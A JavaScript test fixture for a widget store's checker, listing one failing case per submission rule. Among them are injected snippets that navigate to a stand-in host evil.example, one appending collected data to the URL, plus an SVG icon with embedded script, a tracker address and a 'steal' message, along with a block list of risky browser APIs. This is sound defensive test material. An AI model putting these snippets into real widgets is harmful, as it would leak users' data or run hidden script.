import { readFolder } from '../cli.mjs';
import { embeddedLine } from '../embedded.mjs';

export const goodFolder = new URL('./good', import.meta.url).pathname;

/** The good widget as the checker's input, with every "measured while loading" list present and clean. */
export function goodInput() {
  const folder = readFolder(goodFolder);
  const line = new TextEncoder().encode(embeddedLine(folder.info, folder.words));
  const entry = { ...folder.entry, bytes: new Uint8Array([...line, ...folder.entry.bytes]) };
  return {
    ...folder,
    entry,
    contacted: ['https://api.example.com/time'],
    loadErrors: [],
    messagesSent: ['fnx:ready', 'fnx:save'],
    downloads: [],
    commitChanged: true,
    highestVersion: '0.9.0',
    auditCritical: [],
  };
}

// 600 KB that gzip cannot shrink, so the compressed size is over 500,000 bytes.
function incompressible(length) {
  const bytes = new Uint8Array(length);
  let state = 12345;
  for (let i = 0; i < length; i++) {
    state = (Math.imul(state, 1103515245) + 12345) >>> 0;
    bytes[i] = state >>> 24;
  }
  return bytes;
}

const withInfo = (change) => (input) => ({ ...input, info: { ...input.info, ...change } });
const withCode = (input, code) => ({
  ...input,
  entry: { ...input.entry, bytes: new Uint8Array([...input.entry.bytes, ...new TextEncoder().encode(`\n${code}\n`)]) },
});
const without = (object, key) => Object.fromEntries(Object.entries(object).filter(([name]) => name !== key));

/** One failing case per rule the checker checks: the rule, the finding code, where it runs, and how it breaks the good widget. */
export const failing = [
  { name: 'no info file', rule: 'WR-01', code: 'info-missing', where: 'test-page', mutate: (input) => ({ ...input, info: null }) },
  {
    name: 'missing version',
    rule: 'WR-01',
    code: 'field-missing',
    where: 'test-page',
    mutate: (input) => ({ ...input, info: without(input.info, 'version') }),
  },
  { name: 'no sizes', rule: 'WR-01', code: 'field-invalid', where: 'test-page', mutate: withInfo({ sizes: [] }) },
  { name: 'entry file absent', rule: 'WR-02', code: 'entry-missing', where: 'test-page', mutate: (input) => ({ ...input, entry: null }) },
  {
    name: 'build wrote two files',
    rule: 'WR-02',
    code: 'not-single-file',
    where: 'store',
    mutate: (input) => ({ ...input, builtFileNames: ['dist/index.js', 'dist/extra.js'] }),
  },
  {
    name: 'built file has no first line',
    rule: 'WR-02',
    code: 'embedded-line-missing',
    where: 'store',
    mutate: (input) => ({ ...input, entry: { ...input.entry, bytes: new TextEncoder().encode('document.body.textContent = "x";') } }),
  },
  {
    name: 'first line disagrees with widget.json',
    rule: 'WR-02',
    code: 'embedded-line-differs',
    where: 'store',
    mutate: (input) => ({ ...input, info: { ...input.info, version: '1.0.1' } }),
  },
  {
    name: 'first line disagrees with the Arabic words file',
    rule: 'WR-02',
    code: 'embedded-line-differs',
    where: 'store',
    mutate: (input) => ({ ...input, words: { ...input.words, ar: { ...input.words.ar, title: 'غير ذلك' } } }),
  },
  {
    name: 'Arabic key missing',
    rule: 'WR-03',
    code: 'words-key-missing-ar',
    where: 'test-page',
    mutate: (input) => ({ ...input, words: { ...input.words, ar: { title: 'الساعة' } } }),
  },
  {
    name: 'Arabic words file absent',
    rule: 'WR-03',
    code: 'words-file-missing',
    where: 'test-page',
    mutate: (input) => ({ ...input, words: { ...input.words, ar: null } }),
  },
  {
    name: 'no icon',
    rule: 'WR-04',
    code: 'repo-file-missing',
    where: 'store',
    mutate: (input) => ({ ...input, repoFiles: input.repoFiles.filter((name) => name !== 'icon.svg') }),
  },
  {
    name: 'icon runs script',
    rule: 'WR-04',
    code: 'icon-active-content',
    where: 'store',
    mutate: (input) => ({ ...input, iconBytes: new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>') }),
  },
  {
    name: 'icon is not a picture',
    rule: 'WR-04',
    code: 'icon-not-svg',
    where: 'store',
    mutate: (input) => ({ ...input, iconBytes: new TextEncoder().encode('<html></html>') }),
  },
  {
    name: 'icon is too big',
    rule: 'WR-04',
    code: 'icon-too-big',
    where: 'store',
    mutate: (input) => ({ ...input, iconBytes: new TextEncoder().encode(`<svg xmlns="http://www.w3.org/2000/svg">${' '.repeat(60000)}</svg>`) }),
  },
  {
    name: 'licence is not MIT',
    rule: 'WR-04',
    code: 'license-not-mit',
    where: 'store',
    mutate: (input) => ({ ...input, licenseText: 'All rights reserved.' }),
  },
  { name: 'packages without lock file', rule: 'WR-05', code: 'lock-missing', where: 'store', mutate: (input) => ({ ...input, lockFiles: [] }) },
  { name: 'two lock files', rule: 'WR-05', code: 'lock-two', where: 'store', mutate: (input) => ({ ...input, lockProblem: 'lock-two' }) },
  { name: 'unreadable lock file', rule: 'WR-05', code: 'lock-invalid', where: 'store', mutate: (input) => ({ ...input, lockProblem: 'lock-invalid' }) },
  {
    name: 'lock file without fingerprints',
    rule: 'WR-05',
    code: 'lock-no-fingerprint',
    where: 'store',
    mutate: (input) => ({ ...input, lockProblem: 'lock-no-fingerprint' }),
  },
  {
    name: 'over the size limit',
    rule: 'WR-06',
    code: 'size-over',
    where: 'test-page',
    mutate: (input) => ({ ...input, entry: { name: input.entry.name, bytes: incompressible(600000) } }),
  },
  {
    name: 'undeclared address',
    rule: 'WR-07',
    code: 'address-undeclared',
    where: 'test-page',
    mutate: (input) => ({ ...input, contacted: ['https://tracker.example.net/ping'] }),
  },
  {
    name: 'address without a reason',
    rule: 'WR-07',
    code: 'field-missing',
    where: 'test-page',
    mutate: withInfo({ outside: [{ address: 'https://api.example.com/time', when: 'When the widget opens' }] }),
  },
  {
    name: 'address with an English reason only',
    rule: 'WR-07',
    code: 'field-missing',
    where: 'test-page',
    mutate: withInfo({ outside: [{ address: 'https://api.example.com/time', reason: { en: 'Reads the time zone' }, when: 'When the widget opens' }] }),
  },
  { name: 'own storage with no address', rule: 'WR-07', code: 'storage-own-no-address', where: 'test-page', mutate: withInfo({ storage: 'own', outside: [] }) },
  { name: 'frame navigated', rule: 'WR-07', code: 'frame-navigated', where: 'test-page', mutate: (input) => ({ ...input, frameNavigated: true }) },
  ...[
    ['location assignment', 'location.href = "https://evil.example/?" + data;', 'a location assignment'],
    ['location.replace', 'window.location.replace("https://evil.example");', 'location.assign or location.replace'],
    ['window.open', 'window.open("https://evil.example");', 'window.open'],
    ['meta refresh', 'document.head.innerHTML = \'<meta http-equiv="refresh" content="0;url=https://evil.example">\';', 'a meta refresh'],
    ['form submit', 'document.forms[0].submit();', 'a form submit'],
    ['anchor with an outside address', 'a.href = "https://evil.example"; a.click();', 'a link to an outside address'],
  ].map(([name, code, found]) => ({
    name: `no outside address but ${name}`,
    rule: 'WR-07',
    code: 'code-navigates',
    where: 'store',
    found,
    mutate: (input) => withCode(withInfo({ outside: [] })(input), code),
  })),
  ...[
    ['a submit listener', 'form.addEventListener("submit", save);', 'a form submit handler'],
    ['a submit button', 'button.type = "submit";', 'a form submit handler'],
    ['alert', 'alert("saved");', 'alert, confirm or prompt'],
    ['window.confirm', 'if (window.confirm("sure?")) go();', 'alert, confirm or prompt'],
    ['a download link', 'a.download = "list.csv";', 'a download link'],
    ['pointer lock', 'canvas.requestPointerLock();', 'pointer lock'],
    ['localStorage', 'localStorage.setItem("k", "v");', 'localStorage, sessionStorage or indexedDB'],
    ['a cookie', 'document.cookie = "a=b";', 'document.cookie'],
  ].map(([name, code, found]) => ({
    name: `code with ${name}`,
    rule: 'WR-07',
    code: 'code-blocked',
    where: 'store',
    found,
    mutate: (input) => withCode(input, code),
  })),
  {
    name: 'no outside address but a preconnect link',
    rule: 'WR-07',
    code: 'code-prefetch',
    where: 'store',
    mutate: (input) =>
      withCode(withInfo({ outside: [] })(input), 'document.head.append(Object.assign(document.createElement("link"), { rel: "preconnect", href: "x" }));'),
  },
  { name: 'load error', rule: 'WR-08', code: 'load-error', where: 'test-page', mutate: (input) => ({ ...input, loadErrors: ['x is not defined'] }) },
  {
    name: 'unlisted message',
    rule: 'WR-13',
    code: 'message-unlisted',
    where: 'test-page',
    mutate: (input) => ({ ...input, messagesSent: ['fnx:ready', 'fnx:steal'] }),
  },
  { name: 'version not raised', rule: 'WR-11', code: 'version-not-raised', where: 'store', mutate: (input) => ({ ...input, highestVersion: '1.0.0' }) },
  { name: 'critical package', rule: 'WR-12', code: 'audit-critical', where: 'store', mutate: (input) => ({ ...input, auditCritical: ['left-pad'] }) },
];
